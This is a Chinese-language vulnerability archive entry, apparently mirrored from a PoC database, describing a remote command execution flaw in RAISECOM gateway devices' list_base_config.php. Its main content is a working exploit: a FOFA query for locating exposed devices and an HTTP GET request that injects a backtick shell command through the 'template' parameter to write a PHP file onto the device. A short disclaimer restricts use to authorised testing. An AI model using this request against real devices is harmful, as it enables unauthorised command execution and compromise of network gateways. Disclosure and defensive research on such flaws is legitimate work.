---
title: RAISECOM网关设备list_base_config.php存在远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: RAISECOM
published: '2024-07-26'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7656.html
biupoc_url: https://poc.biu.life/ti/T8oexAQpAWiEKh6iC7f070GESu96RTpK889KZSx7yIXm_6nb4ORQKmRmRt6qzX29Afgys3wQx3INZCgW7yJ_89Dpu52KlRHReKve7gPquVttowFHl_qt_zkG_Wgnp2NBCw
references:
- https://www.ddpoc.com/DVB-2024-7656.html
---

# RAISECOM网关设备list_base_config.php存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T8oexAQpAWiEKh6iC7f070GESu96RTpK889KZSx7yIXm_6nb4ORQKmRmRt6qzX29Afgys3wQx3INZCgW7yJ_89Dpu52KlRHReKve7gPquVttowFHl_qt_zkG_Wgnp2NBCw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：RAISECOM
- **收录日期**：2024-07-26
- **PoC 状态**：Public

## 描述

RAISECOM网关设备，作为网络间的连接器或协议转换器，能够在多个网络间提供数据转换服务。RAISECOM网关设备list_base_config.php存在远程命令执行漏洞，攻击者可以通过该漏洞执行任意命令，获取大量敏感信息。

## PoC

```http
# RAISECOM网关设备list_base_config.php存在远程命令执行漏洞



## fofa



```yaml

body="/images/raisecom/back.gif"

```



## poc



```java

GET /vpn/list_base_config.php?type=mod&parts=base_config&template=%60echo+-e+%27%3C%3Fphp+phpinfo%28%29%3B%3F%3E%27%3E%2Fwww%2Ftmp%2Finfo.php%60 HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36



```



文件路径`http://ip/tmp/info.php`
```

独立文件：[`pocs/2024/2024_raisecom网关设备list-base-config-php存在远程命令执行漏洞.http`](../../pocs/2024/2024_raisecom网关设备list-base-config-php存在远程命令执行漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7656.html
